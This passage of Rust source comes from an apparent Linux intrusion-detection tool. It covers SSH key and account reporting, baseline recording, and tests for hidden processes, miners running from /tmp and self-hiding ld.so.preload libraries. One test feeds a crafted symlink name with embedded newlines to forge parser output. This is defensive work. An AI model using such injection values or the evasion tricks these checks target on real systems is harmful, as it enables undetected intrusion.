    lines.push(sys::row("SUID programs", format!("{}{}", suid, all)));
    lines.extend(own.iter().take(20).map(|p| sys::row("", format!("{} {}", p, color::gray("no package")))));

    let now = s.snapshot();
    let of_git = s.keys().of_git;
    let logins: Vec<String> = now
        .accounts
        .iter()
        .filter(|(_, a)| a.login || a.uid == 0)
        .map(|(name, a)| if a.uid == 0 { format!("{} (uid 0)", name) } else { name.clone() })
        .collect();
    lines.push(sys::row("can log in", some_of(&logins, 20)));
    let away: BTreeSet<String> = now.keys.iter().map(|k| k.account.clone()).filter(|name| !now.accounts.contains_key(name)).collect();
    if !away.is_empty() {
        let list = some_of(&away.into_iter().collect::<Vec<_>>(), 20);
        lines.push(sys::row("", format!("{} {}", list, color::gray("with an SSH key; the account is one of a directory service"))));
    }
    let groups: Vec<String> = now
        .members
        .iter()
        .filter_map(|(g, m)| {
            let list: Vec<String> = m.iter().filter(|u| s.uid_of(u) != Some(0)).cloned().collect();
            (!list.is_empty()).then(|| format!("{}: {}", g, list.join(", ")))
        })
        .collect();
    lines.push(sys::row("strong groups", if groups.is_empty() { color::gray("nobody") } else { groups.join(" · ") }));
    let baseline = match &s.baseline {
        Baseline::Known(b) => format!("{} {}", b.day(), color::gray(&format!("({})", BASELINE))),
        Baseline::Damaged => color::red("damaged"),
        Baseline::None => color::gray(&format!("none yet ({} update)", CMD)),
    };
    lines.push(sys::row("baseline", baseline));

    lines.push(String::new());
    let keys: Vec<Vec<String>> = now
        .keys
        .iter()
        .map(|k| vec![k.account.clone(), k.kind.clone(), k.fingerprint.clone(), printable(&k.comment, 40), color::gray(s.date(&k.path))])
        .collect();
    if keys.is_empty() {
        lines.push(sys::row("SSH keys", color::gray("none")));
    } else {
        lines.extend(sys::table(&["SSH key of", "type", "fingerprint", "comment", "file changed"], &keys));
    }
    if of_git > 0 {
        let text = format!("and {} of users of a git server, which can only start its program", plural(of_git, "key", "keys"));
        lines.push(format!("  {}", color::gray(&text)));
    }
    for text in without_key(&now) {
        lines.push(format!("  {}", color::gray(&format!("and {}", text))));
    }
    let files: Vec<Vec<String>> = s
        .own_files()
        .into_iter()
        .filter(|(_, area)| area.is_kept())
        .map(|(f, area)| vec![area.label().to_string(), shown(&f.path), color::gray(&f.date)])
        .collect();
    if !files.is_empty() {
        lines.push(String::new());
        lines.extend(sys::table(&["not from a package", "file", "changed"], &files));
    }
    for (_, what) in &s.gaps {
        lines.push(color::yellow(&format!("  could not read everything: {}", what)));
    }
    if !s.unread.is_empty() {
        lines.push(color::yellow(&format!("  could not be read to the end: files of {}", s.names_of_unread())));
    }
    lines.join("\n")
}

// ---------------------------------------------------------------------------------------------------------------------
// Update: record the baseline
// ---------------------------------------------------------------------------------------------------------------------

/// What a snapshot holds, one line per kind.
fn summary(now: &Snapshot) -> Vec<(&'static str, String)> {
    let mut per_account: BTreeMap<&str, usize> = BTreeMap::new();
    for key in &now.keys {
        *per_account.entry(&key.account).or_default() += 1;
    }
    // people decide with this list whether it is all theirs: no name may move the cursor
    let mut keys: Vec<String> = per_account.iter().map(|(name, n)| format!("{} {}", shown(name), n)).collect();
    keys.extend(without_key(now));
    let logins: Vec<String> = now.accounts.iter().filter(|(_, a)| a.login || a.uid == 0).map(|(name, _)| shown(name)).collect();
    let groups: Vec<String> = now
        .members
        .iter()
        .filter(|(_, m)| !m.is_empty())
        .map(|(g, m)| format!("{} ({})", shown(g), m.iter().map(|user| shown(user)).collect::<Vec<_>>().join(", ")))
        .collect();
    let files: Vec<String> = now.files.keys().map(|path| shown(path)).collect();
    let programs: Vec<String> = now.programs.keys().map(|path| shown(path)).collect();
    let or_none = |list: &[String], max| if list.is_empty() { "none".to_string() } else { some_of(list, max) };
    vec![
        ("SSH keys", or_none(&keys, 10)),
        ("can log in", or_none(&logins, 10)),
        ("strong groups", or_none(&groups, 10)),
        ("own files", or_none(&files, 12)),
        ("SUID, modules", or_none(&programs, 8)),
    ]
}

/// `2 lines in /home/lena/.ssh/authorized_keys that sq can't read as a key`
fn without_key(now: &Snapshot) -> Vec<String> {
    let lines = |(path, sums): (&String, &BTreeSet<String>)| {
        format!("{} in {} that sq can't read as a key", plural(sums.len(), "line", "lines"), shown(path))
    };
    now.odd_key_lines.iter().map(lines).collect()
}

fn counts(now: &Snapshot) -> String {
    let logins = now.accounts.values().filter(|a| a.login || a.uid == 0).count();
    format!(
        "{}, {} that can log in, {} and {} outside the packages",
        plural(now.keys.len(), "SSH key", "SSH keys"),
        plural(logins, "account", "accounts"),
        plural(now.files.len(), "file (cron, services, sudo, login rules)", "files (cron, services, sudo, login rules)"),
        plural(now.programs.len(), "SUID program or login module", "SUID programs or login modules"),
    )
}

fn write_baseline(now: &Snapshot) -> Result<(), String> {
    let text = serde_json::to_string_pretty(now).map_err(|e| e.to_string())?;
    sys::write_root_file_perm(BASELINE, &format!("{}\n", text), sys::Perm::Always("0600"))
}

/// Record the present state without questions, for `sq linux watch`: as root, or after `sys::sudo_validate`. Not while
/// something looks like a break-in: it would count as normal from then on. Returns one line about what was recorded.
pub fn save_baseline() -> Result<String, String> {
    let s = load_state(SEARCH_RECORDING);
    let now = recordable(&s)?;
    match open_signs(&s).len() {
        0 => write_baseline(&now)?,
        n => return Err(format!("{} to look at first ({} review), then {} update", plural(n, "finding", "findings"), CMD, CMD)),
    }
    let without = if s.unread.is_empty() { String::new() } else { format!("; without the files of {}", s.names_of_unread()) };
    Ok(format!("recorded in {}: {}{}", BASELINE, counts(&now), without))
}

fn open_signs(s: &IntrusionState) -> Vec<Finding> {
    let mut signs = Vec::new();
    review_signs(s, &mut signs);
    signs.retain(Finding::is_open);
    signs
}

/// The snapshot to write, unless something could not be read: what is missing in a baseline is a false alarm later. One
/// account that makes its files unreadable does not stop it: what the baseline knew about it stays.
fn recordable(s: &IntrusionState) -> Result<Snapshot, String> {
    if !s.root {
        return Err("it can only be recorded as root".to_string());
    }
    if let Some((_, what)) = s.gaps.first() {
        return Err(format!("not everything could be read: {}", what));
    }
    if s.installing {
        return Err("a package is being installed right now: try again when that is done".to_string());
    }
    let mut now = s.snapshot();
    if let Some(old) = s.baseline.known() {
        let known: BTreeSet<(String, String)> = now.keys.iter().map(|k| (k.account.clone(), k.fingerprint.clone())).collect();
        let missing = |k: &&Key| s.is_unread(&k.path) && !known.contains(&(k.account.clone(), k.fingerprint.clone()));
        now.keys.extend(old.keys.iter().filter(missing).cloned());
        for (path, sums) in old.files.iter().filter(|(path, _)| s.is_unread(path)) {
            now.files.entry(path.clone()).or_insert_with(|| sums.clone());
        }
        for (path, sums) in old.odd_key_lines.iter().filter(|(path, _)| s.is_unread(path)) {
            now.odd_key_lines.entry(path.clone()).or_default().extend(sums.iter().cloned());
        }
        let unsearched = |path: &str| s.unsearched.iter().any(|folder| below(path, folder));
        for (list, before) in [(&mut now.programs, &old.programs), (&mut now.packaged_programs, &old.packaged_programs)] {
            for (path, record) in before.iter().filter(|(path, _)| unsearched(path)) {
                list.entry(path.clone()).or_insert_with(|| record.clone());
            }
        }
        // what was searched to the end once is known
        now.unsearched.retain(|folder| old.unsearched.contains(folder));
    }
    Ok(now)
}

fn run_update(args: &[String]) {
    let opts = sys::parse_or_exit(CMD, args, &[], &[]);
    if opts.help {
        return print_help();
    }
    let real = sys::require_linux(opts.dry_run);
    if !real {
        println!("would record SSH keys, accounts, sudo rules, cron jobs, services and login rules in {}", BASELINE);
        return println!("{}", color::gray("dry run: nothing changed"));
    }
    sys::prepare_root_reads(false);
    let s = load_state(SEARCH_RECORDING);
    let now = recordable(&s).unwrap_or_else(|e| {
        eprintln!("{} nothing was recorded: {}", color::bold_red("error:"), e);
        std::process::exit(1);
    });

    let signs = open_signs(&s);
    let (found, gone) = s.baseline.known().map(|old| changes(old, &s)).unwrap_or_default();
    let found: Vec<Finding> = found.into_iter().filter(Finding::is_open).collect();
    if let Some(old) = s.baseline.known()
        && found.is_empty()
        && gone.is_empty()
        && (Snapshot { taken: old.taken, version: old.version, ..now.clone() }) == *old
    {
        return println!("{} nothing changed since the baseline of {} ({})", color::green("✓"), old.day(), BASELINE);
    }

    let show = |f: &Finding| println!("  {} {}", f.level.mark(), f.message);
    if !signs.is_empty() {
        println!("{}", color::bold_red("look at this first: a baseline taken after a break-in calls the intruder normal"));
        signs.iter().for_each(show);
        println!("  {}", color::gray(&format!("details: {} review", CMD)));
        println!();
    }
    println!("recorded as normal:");
    for (label, value) in summary(&now) {
        println!("{}", sys::row(label, value));
    }
    if !s.unread.is_empty() {
        let text = format!("not recorded, because they could not be read to the end: files of {}", s.names_of_unread());
        println!("  {} {}", color::yellow("⚠"), text);
    }
    if let Some(old) = s.baseline.known() {
        println!();
        println!("different from the baseline of {}:", old.day());
        found.iter().for_each(show);
        gone.iter().for_each(|g| println!("  {} gone: {}", color::gray("·"), g));
        if found.is_empty() && gone.is_empty() {
            println!("  {}", color::gray("only details"));
        }
    }
    println!();
    println!("will write {} {}", color::cyan(BASELINE), color::gray("(only root can read it; checksums of the files, not their text)"));
    if !sys::confirm_apply(&opts, "is all of this yours, and should it be the baseline?") {
        return;
    }
    if !sys::sudo_validate() {
        std::process::exit(1);
    }
    if let Err(e) = write_baseline(&now) {
        eprintln!("{} {}", color::bold_red("error:"), e);
        std::process::exit(1);
    }
    println!("{} recorded: {}", color::green("✓"), counts(&now));
    println!("  what is new from now on: {}", color::yellow(&format!("{} review", CMD)));
}

// ---------------------------------------------------------------------------------------------------------------------
// Actions
// ---------------------------------------------------------------------------------------------------------------------

fn search_time() -> u32 {
    if sys::stdin_is_terminal() { SEARCH_WAITING } else { SEARCH_ALONE }
}

pub fn collect_review() -> Vec<Finding> {
    review(&load_state(search_time()))
}

pub fn run(args: &[String]) {
    match args.first().map(String::as_str) {
        None => run_show(&[]),
        Some("-h" | "--help" | "help") => print_help(),
        Some("show") => run_show(&args[1..]),
        Some("review") => run_review(&args[1..]),
        Some("update") => run_update(&args[1..]),
        Some(a) if a.starts_with('-') => run_show(args),
        Some(other) => sys::unknown_action(CMD, other),
    }
}

fn run_show(args: &[String]) {
    let opts = sys::parse_or_exit(CMD, args, &[], &["--no-sudo"]);
    if opts.help {
        return print_help();
    }
    sys::require_linux(false);
    sys::prepare_root_reads(opts.has("--no-sudo"));
    util::print(render_show(&load_state(search_time())));
}

fn run_review(args: &[String]) {
    let opts = sys::parse_or_exit(CMD, args, &[], sys::REVIEW_FLAGS);
    if opts.help {
        return print_help();
    }
    sys::require_linux(false);
    sys::prepare_root_reads(opts.has("--no-sudo"));
    sys::finish_topic_review("intrusion", collect_review(), &opts);
}

pub fn print_help() {
    let actions = color::bold_green("actions:");
    let update = color::bold_green("update options:");
    let common = color::bold_green("common options:");
    let examples = color::bold_green("examples:");
    util::print(format!(
        r#"
info : signs that somebody is already in, and what changed since you last looked
usage: sq linux intrusion [show|review|update] [options]

{actions}
  show      (default) what an intruder would add or change: SSH keys, accounts, groups, and the cron jobs,
            services, sudo rules, login rules and SSH server settings that no package brought
  review    programs that run from /tmp, from RAM or from a deleted file, that pose as the kernel, or that
            ps does not show; a library forced into every program; SUID programs and login programs that no
            package installed like that; cron jobs, services and login scripts that load code from elsewhere
            and run it; and everything that is new since the baseline
  update    record what is there now as normal, in {baseline}
            (after showing it). Run it again after your own changes: that accepts them

{update}
  -y, --yes          don't ask for the confirmation
  --dry-run          show what would be recorded

{common}
  --no-sudo          show/review: never ask for the sudo password (nothing can be checked then)
  -h, --help         show this help message

quiet : files that a package brought and that are as it brought them are never a finding, so updates do not
        show up here. An installer that works in /tmp for a moment is only mentioned. The keys that a git
        server (Gitea, GitLab, ...) writes for its users are left out: they can only start its program, as
        long as that account can't change it. So are the keys that Google Cloud and DigitalOcean add for a
        few minutes
accept: sq linux accept <id> accepts a finding about a file, a program, a key or an account only for what it
        is now: when that changes, the finding is back
note  : whoever is root can hide from these checks, and change the baseline too: a quiet review is a good
        sign, not a proof. Record the baseline while you trust the server, best right after its setup
privacy: a suspicious line is never printed (there may be a password in it), only its file and number; the
        baseline holds checksums of lines, not the lines

{examples}
  sq linux intrusion
  sq linux intrusion review
  sq linux intrusion update --dry-run
  sq linux intrusion update"#,
        baseline = BASELINE,
    ));
}

#[cfg(test)]
mod tests {
    use super::super::finding::{plain, without_mark};
    use super::*;
    #[cfg(target_os = "linux")]
    use std::os::unix::fs::PermissionsExt;

    /// 2026-12-24 12:00 UTC
    const NOW: u64 = 1_798_113_600;
    /// The cgroup of a container.
    const WEB: &str = "0::/system.slice/docker-1111111111111111111111111111111111111111111111111111111111111111.scope\n";
    const LENA: &str = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKZSYLtIcoiXulKc0y2wV1L2R6Nuu1ZtF50cLBAOuius lena@laptop";
    const LENA_ID: &str = "SHA256:wcPVCFmFfWMQ+rFvZ02NCYJKQBjfVK8eEi0KfIUIbZs";
    const DEPLOY: &str = "ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBAk/scFdMOts4TMMFkDsG++1ZKFsd7JyU17A1gWMWZpr5EjyBmdC3bP+FsQwZgBHUJq/LOizxKzXHfnjzBeKRAU= ci deploy key";
    const DEPLOY_ID: &str = "SHA256:RcgLOQXRvnKIsH9gr2bxyvSRUBesKDoybTwY2/ArJdU";
    const PASSWD: &str = "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n\
        lena:x:1000:1000::/home/lena:/bin/bash\npostgres:x:114:120::/var/lib/postgresql:/bin/bash\n";

    fn messages(findings: &[Finding]) -> Vec<String> {
        findings.iter().map(|f| format!("{} {} {}", f.level.name(), without_mark(&f.key), plain(&f.message))).collect()
    }

    fn details(f: &Finding) -> String {
        f.details.iter().map(|d| plain(d)).collect::<Vec<_>>().join("\n")
    }

    fn program(exe: &str, uid: u32, age: i64) -> Process {
        Process { pid: 700, name: base(exe).into(), exe: exe.into(), uid: Some(uid), age, args: vec![exe.into()], ..Process::default() }
    }

    fn file(path: &str, content: &str) -> File {
        File { path: path.into(), date: "2026-12-20 10:15".into(), md5: format!("md5 of {}", content), content: content.into(), link: None }
    }

    fn packages(files: &[(&str, &str, Option<&str>)]) -> Packages {
        let files = files.iter().map(|(path, package, md5)| (path.to_string(), (package.to_string(), md5.map(String::from))));
        Packages { known: true, files: files.collect() }
    }

    fn suid(path: &str) -> Special {
        Special {
            path: path.into(),
            mode: "4755".into(),
            uid: 0,
            group: "root".into(),
            date: "2026-12-20 10:15".into(),
            sha256: "ab".into(),
        }
    }

    /// `<kind> <base64>`: a key of this type with this number in it.
    fn foreign_key(kind: &str, n: usize) -> String {
        use base64::Engine;
        let number = [&[0x70][..], &(n as u64).to_be_bytes()].concat();
        let field = |f: &[u8]| [&(f.len() as u32).to_be_bytes()[..], f].concat();
        let blob = [field(kind.as_bytes()), field(&[1, 0, 1]), field(&number)].concat();
        format!("{} {}", kind, base64::engine::general_purpose::STANDARD.encode(blob))
    }

    fn rsa(n: usize) -> String {
        foreign_key("ssh-rsa", n)
    }

    /// A small server as it should be.
    fn healthy() -> IntrusionState {
        let sudoers = "Defaults\tenv_reset\n%sudo\tALL=(ALL:ALL) ALL\n";
        let files = vec![
            file("/etc/sudoers", sudoers),
            file("/etc/crontab", "SHELL=/bin/sh\n17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly\n"),
            file("/etc/cron.d/backup", "0 3 * * * root /usr/local/bin/backup.sh > /dev/null 2>&1\n"),
            file("/etc/pam.d/common-auth", "auth\t[success=1 default=ignore]\tpam_unix.so nullok\nauth\trequisite\tpam_deny.so\n"),
            file("/home/lena/.ssh/authorized_keys", &format!("{}\n", LENA)),
        ];
        let passwd = sys::parse_passwd(PASSWD);
        IntrusionState {
            root: true,
            now: NOW,
            processes: vec![program("/usr/lib/systemd/systemd", 0, 9 * DAY), program("/usr/sbin/nginx", 33, 2 * DAY)],
            key_files: key_files(DEFAULT_KEY_FILES, &passwd),
            passwd,
            groups: sys::parse_group("root:x:0:\nsudo:x:27:lena\ndocker:x:998:\nwww-data:x:33:\n"),
            passwords: users::parse_shadow("root:!:\nwww-data:*:\nlena:x:\npostgres:!:\n"),
            files,
            special: vec![suid("/usr/bin/su"), suid("/usr/bin/sudo")],
            login_programs: BTreeMap::from([("/usr/sbin/sshd".to_string(), "5ad".to_string())]),
            packages: packages(&[
                ("/etc/sudoers", "sudo", Some(&format!("md5 of {}", sudoers))),
                ("/etc/crontab", "cron", Some("another one")),
                ("/usr/bin/su", "util-linux", None),
                ("/usr/bin/sudo", "sudo", None),
                ("/usr/sbin/sshd", "openssh-server", Some("5ad")),
            ]),
            preload: Some(String::new()),
            ..IntrusionState::default()
        }
    }

    /// The same server, after its present state was recorded.
    fn recorded(mut s: IntrusionState) -> IntrusionState {
        s.baseline = Baseline::Known(Box::new(s.snapshot()));
        s
    }

    // --- places and programs ---

    #[test]
    fn test_places() {
        for path in ["/tmp/x", "/var/tmp/a/b", "/dev/shm/x", "/run/shm/x"] {
            assert!(in_temp(path), "{path}");
        }
        for path in ["/tmpfiles/x", "/home/lena/tmp/x", "/usr/lib/tmp/x", "/var/lib/x"] {
            assert!(!in_temp(path), "{path}");
        }
        for path in ["/tmp/.x/kinsing", "/tmp/.X11-unix/a", "/var/tmp/.../sh", "/tmp/a/ /sh", "/dev/shm/x", "/dev/x", "/memfd:a"] {
            assert!(is_odd_place(path), "{path}");
        }
        // deeper down a dot is normal, and programs in Rust call their folders .tmpAb12Cd
        for path in ["/tmp/build/node_modules/.pnpm/esbuild/bin/esbuild", "/tmp/.tmpAb12Cd/helper", "/tmp/x", "/usr/bin/x"] {
            assert!(!is_odd_place(path), "{path}");
        }
        for path in ["/usr/bin/.sshd", "/etc/.x/miner", "/.cache/x", "/run/.x"] {
            assert!(is_hidden_in_system(path), "{path}");
        }
        for path in ["/home/lena/.local/bin/x", "/root/.acme.sh/acme.sh", "/opt/.x/y", "/run/user/1000/.mount_x/y", "/usr/bin/x.y"] {
            assert!(!is_hidden_in_system(path), "{path}");
        }
        assert!(!is_hidden_in_system("/etc/.pihole/automated install/basic-install.sh"));
        assert_eq!(unpacked("/tmp/.mount_abc/usr/bin/app", 90 * DAY), Some("an AppImage"));
        assert_eq!(unpacked("/memfd:runc_cloned:/proc/self/exe", 5), Some("the container runtime"));
        assert_eq!(unpacked("/var/tmp/mkinitramfs_x/bin/y", 60), Some("the tool that makes the boot image"));
        assert_eq!(unpacked("/tmp/ansible-x/y", HOUR), Some("Ansible"));
        assert_eq!(unpacked("/var/tmp/.root_1a2b3c_salt/running_data/x", HOUR), Some("Salt"));
        assert_eq!(unpacked("/var/tmp/.x/y_salt", HOUR), None);
        // nobody builds for days: something else has taken the name
        assert_eq!(unpacked("/tmp/ansible-x/y", 2 * DAY), None);
        assert_eq!(unpacked("/tmp/x", 5), None);
        assert_eq!(folder("/var/tmp/.x/y"), "a hidden folder in /var/tmp");
        assert_eq!(folder("/tmp/x"), "/tmp");
        assert_eq!(folder("/dev/x"), "/dev");
    }

    fn stat(pid: u32, comm: &str, state: char, flags: u64, start: i64) -> String {
        format!("/proc/{pid}/stat:{pid} ({comm}) {state} 1 {pid} {pid} 0 -1 {flags} 9 9 0 0 1 2 0 0 20 0 1 0 {start} 0 0\n")
    }

    #[test]
    fn test_parse_look() {
        assert_eq!(parse_stat("7 (a) b (c) S 1 7 7 0 -1 4194304 0 0 0 0 0 0 0 0 20 0 1 0 500 0"), Some(("a) b (c".into(), false, 500)));
        assert_eq!(parse_stat("7 (gone) Z 1 7 7 0 -1 4194304 0 0 0 0 0 0 0 0 20 0 1 0 500 0"), None);
        assert_eq!(parse_stat("nonsense"), None);
        let out = "exe\t/proc/1\t/usr/lib/systemd/systemd\nexe\t/proc/2\t\nexe\t/proc/50\t/tmp/x?exe\ncwd\t/proc/50\t/dev/shm\n\
             exe\t/proc/60\t/usr/sbin/nginx (deleted)\nexe\t/proc/70\t/memfd:a (deleted)\nexe\t/proc/80\t\nexe\t/proc/81\t\n"
            .to_string()
            + &stat(1, "systemd", 'S', 4_194_560, 10)
            + &stat(2, "kworker/0:1", 'I', 69_238_880, 10)
            + &stat(50, "x", 'S', 4_194_304, 60_010)
            + &stat(60, "nginx", 'S', 4_194_304, 360_010)
            + &stat(70, "a", 'S', 4_194_304, 720_010)
            + &stat(80, "postgres", 'S', 4_194_304, 360_010)
            + &stat(81, "ending", 'R', 4_194_304, 720_000)
            + &stat(82, "started-later", 'R', 4_194_304, 720_010)
            + "/proc/80/cmdline:postgres\0\n/proc/82/cmdline:ls\0\n/proc/1/cmdline:/sbin/init\0splash\0\n/proc/50/cmdline:sh\0-c\0echo a\n/proc/50/cmdline:echo b\0\n/proc/60/cmdline:nginx: master\0\n\
               shadow\troot:!:\nshadow\tlena:x:\nshadow\tguest::\ncrontab\tkim\nhome\t1000\nhome\t50001\n\
               keys\t.ssh/authorized_keys\nmore\t/etc/ssh/keys/%u\n@@end\n";
        let look = parse_look(&out);
        assert!(look.complete);
        assert_eq!(look.key_files, ".ssh/authorized_keys /etc/ssh/keys/%u");
        assert_eq!(look.passwords["lena"], PwStatus::Usable);
        assert_eq!(look.passwords["root"], PwStatus::Locked);
        assert_eq!(look.passwords["guest"], PwStatus::Empty);
        assert_eq!((look.crontabs, look.homes), (vec!["kim".to_string()], BTreeSet::from([1000, 50_001])));
        let find = |pid| look.processes.iter().find(|p| p.pid == pid).unwrap();
        assert_eq!((find(1).age, find(1).kernel, find(2).kernel), (7_200, false, true));
        assert_eq!((find(50).exe.as_str(), find(50).folder.as_str(), find(50).deleted), ("/tmp/x?exe", "/dev/shm", false));
        // one that has ended or has just started is in the list all the same
        assert!(look.listed.contains(&82) && look.listed.len() == 8);
        assert_eq!(find(50).args, ["sh", "-c", "echo a\necho b"]);
        assert_eq!((find(60).exe.as_str(), find(60).deleted, find(60).age), ("/usr/sbin/nginx", true, 3_600));
        // a program from memory never had a file
        assert_eq!((find(70).exe.as_str(), find(70).deleted), ("/memfd:a", false));
        // not a thread of the kernel, and still no file: root of a container may not see it
        assert_eq!(look.processes.iter().filter(|p| p.unseen).map(|p| p.pid).collect::<Vec<_>>(), [80]);
        assert!(!look.processes.iter().any(|p| p.pid == 82));
        // sshd did not answer: its default, and what is in its configuration for some accounts
        let look = parse_look("more\t/etc/ssh/keys/%u\n");
        assert_eq!((look.key_files.as_str(), look.complete), (".ssh/authorized_keys .ssh/authorized_keys2 /etc/ssh/keys/%u", false));
    }

    /// Run one of the scripts as it is, without root.
    #[cfg(target_os = "linux")]
    fn run_script(script: &str, args: &[&str]) -> String {
        let out = std::process::Command::new("sh").args(["-c", script, "sh"]).args(args).output().unwrap();
        String::from_utf8_lossy(&out.stdout).into_owned()
    }

    /// A new, empty folder for a test.
    #[cfg(target_os = "linux")]
    fn scratch(name: &str) -> std::path::PathBuf {
        let dir = std::env::temp_dir().join(format!("sq-intrusion-{}-{}", name, std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    /// The name of a program is chosen by whoever starts it.
    #[test]
    #[cfg(target_os = "linux")]
    fn test_no_program_makes_up_a_line() {
        let dir = scratch("look");
        for pid in ["1", "50"] {
            std::fs::create_dir(dir.join(pid)).unwrap();
        }
        std::os::unix::fs::symlink("/usr/lib/systemd/systemd", dir.join("1/exe")).unwrap();
        std::os::unix::fs::symlink("/tmp/x\nexe\t/proc/1\t/usr/bin/fine", dir.join("50/exe")).unwrap();
        std::os::unix::fs::symlink("/dev/shm\n@@end", dir.join("50/cwd")).unwrap();
        let find = LOOK.lines().next().unwrap().replace("find /proc", &format!("find {}", dir.display()));
        let out = run_script(&find, &[]).replace(&dir.display().to_string(), "/proc");
        let look = parse_look(&(out + &stat(1, "systemd", 'S', 0, 10) + &stat(50, "x", 'S', 0, 20)));
        let _ = std::fs::remove_dir_all(&dir);
        assert!(!look.complete);
        let find = |pid| look.processes.iter().find(|p| p.pid == pid).unwrap();
        assert_eq!(find(1).exe, "/usr/lib/systemd/systemd");
        assert_eq!(find(50).exe, "/tmp/x?exe\t/proc/1\t/usr/bin/fine");
        assert_eq!(find(50).folder, "/dev/shm?@@end");
        // the closer look, at this test itself
        let me = std::process::id().to_string();
        let out = run_script(DETAILS, &[&me, "/nonexistent", "/etc/passwd", &me, "/etc/passwd", ""]);
        assert_eq!(out.matches(&format!("/proc/{me}/script:")).count(), 1);
        assert_eq!(out.matches(&format!("/proc/{me}/back:")).count(), 1);
        assert_eq!(out.matches(&format!("/proc/{me}/uid:")).count(), 2);
        assert!(seen_directly().contains_key(&std::process::id()));
    }

    #[test]
    fn test_programs_that_hide() {
        let listed = |ids: &[u32]| ids.iter().copied().collect::<BTreeSet<u32>>();
        let before = BTreeMap::from([(1, 10), (50, 900), (51, 950), (52, 960)]);
        // 51 has ended since, and 52 is another program with the same number
        let now = |pid: u32| match pid {
            1 => Some(("systemd".to_string(), false, 10)),
            50 => Some(("kinsing".to_string(), false, 900)),
            52 => Some(("new".to_string(), false, 990)),
            _ => None,
        };
        assert_eq!(hidden_programs(&before, &listed(&[1]), &now), Some(vec![(50, "kinsing".to_string())]));
        assert_eq!(hidden_programs(&before, &listed(&[1, 50]), &now), Some(vec![]));
        // a list without most of them, or without any, is no list
        let many: BTreeMap<u32, i64> = (0..30).map(|n| (n, 1)).collect();
        let same = |_: u32| Some(("x".to_string(), false, 1));
        assert_eq!(hidden_programs(&many, &listed(&[1]), &same), None);
        assert_eq!(hidden_programs(&before, &listed(&[]), &now), None);

        let s = IntrusionState { hidden: vec![(50, "kinsing".into()), (51, "kinsing".into())], ..healthy() };
        let found = review(&s);
        assert_eq!(
            messages(&found)[0],
            "fail hidden-process:kinsing kinsing runs, but ps, ls and the other tools of this server do not show it"
        );
        assert!(details(&found[0]).starts_with("process 50, 51: "));
        assert!(!messages(&found).iter().any(|m| m.contains("no program runs from /tmp")));
        assert!(plain(&render_show(&s)).contains("kinsing process 50: ps and ls do not show it"));

        // the library that does it
        let read = |content: Option<&str>| Collected {
            files: content.map(|c| file(PRELOAD, c)).into_iter().collect(),
            complete: true,
            ..Collected::default()
        };
        assert!(hides_itself(Some("/lib/x.so\n"), &read(None)));
        assert!(hides_itself(Some("/a.so /b.so\n"), &read(Some("/a.so\n"))));
        assert!(hides_itself(None, &read(None)), "it is there, and only root may read it");
        assert!(!hides_itself(Some(""), &read(None)));
        assert!(!hides_itself(Some("/a.so"), &read(Some("/a.so"))));
        assert!(!hides_itself(None, &read(Some("/a.so"))));
        // cut, or too long: that is another finding
        assert!(!hides_itself(Some("/a.so"), &Collected { complete: false, ..read(None) }));
        assert!(!hides_itself(Some("/a.so"), &Collected { too_long: vec![PRELOAD.into()], ..read(None) }));
        let preload = |s: IntrusionState| {
            let mut f = Vec::new();
            review_preload(&s, &mut f);
            messages(&f)
        };
        let s = IntrusionState { preload: Some("/lib/x.so\n".into()), preload_hidden: true, ..healthy() };
        assert_eq!(
            preload(s),
            ["fail hidden-preload /etc/ld.so.preload loads /lib/x.so into every program, and cat and ls of this server do not show that"]
        );
        let s = IntrusionState { preload: None, preload_hidden: true, ..healthy() };
        assert!(preload(s)[0].starts_with("fail hidden-preload /etc/ld.so.preload is there, but ls"));
        // only root may read it, and nothing came back: no green mark
        assert_eq!(preload(IntrusionState { preload: None, ..healthy() }), Vec::<String>::new());
    }

    #[test]
    fn test_details_of_programs() {
        let deleted = |pid, exe: &str| Process { pid, deleted: true, ..program(exe, 0, HOUR) };
        let mut list = vec![deleted(60, "/usr/sbin/nginx"), deleted(61, "/opt/x/server"), program("/usr/bin/ssh", 0, HOUR)];
        let out = format!("/proc/60/back:\n/proc/60/uid:33\n/proc/61/uid:1000\n/proc/61/cgroup:{}", WEB);
        add_details(&mut list, &out);
        assert_eq!((list[0].gone, list[0].uid, list[0].owner()), (false, Some(33), Owner::System));
        assert_eq!((list[1].gone, list[1].uid, list[1].owner()), (true, Some(1000), Owner::Container));
        assert!(!list[2].gone);
        let of = |uid: u32, cgroup: &str, builds| Process { cgroup: cgroup.into(), builds, ..program("/tmp/x", uid, 0) }.owner();
        assert_eq!(of(1000, "0::/user.slice/user-1000.slice/session-4.scope", false), Owner::Person);
        assert_eq!(of(110, "0::/system.slice/jenkins.service", true), Owner::Person);
        assert_eq!(of(110, "0::/system.slice/jenkins.service", false), Owner::System);
        assert_eq!(of(0, "0::/lxc.payload.web/system.slice/cron.service", false), Owner::Guest);
        assert_eq!(of(100_033, "0::/x", false), Owner::Guest);
        // an account of a directory has such a number too
        let of = |cgroup: &str| Process { cgroup: cgroup.into(), local: true, ..program("/tmp/x", 100_033, 0) }.owner();
        assert_eq!(of("0::/user.slice/user-100033.slice/session-4.scope"), Owner::Person);
        assert_eq!(of("0::/lxc.payload.web/system.slice/cron.service"), Owner::Guest);
    }

    fn verdict(p: &Process) -> Option<(Level, String)> {
        judge(p).map(|v| (v.level, format!("{}:{}", v.kind, v.name)))
    }

    #[test]
    fn test_programs_in_temp_folders() {
        use Level::{Fail, Info, Warn};
        // (program, account, cgroup, seconds, level)
        let cases: &[(&str, u32, &str, i64, Option<Level>)] = &[
            // a service has nothing to do there
            ("/tmp/x", 33, "", 60, Some(Info)),
            ("/tmp/x", 33, "", 20 * MINUTE, Some(Warn)),
            ("/tmp/x", 33, "", 2 * HOUR, Some(Fail)),
            ("/var/tmp/.x/y", 33, "", 30, Some(Info)),
            ("/dev/shm/x", 33, "", 2 * MINUTE, Some(Warn)),
            ("/dev/shm/x", 33, "", 20 * MINUTE, Some(Fail)),
            ("/memfd:x", 0, "", 20 * MINUTE, Some(Fail)),
            // root may be a person who tries something out
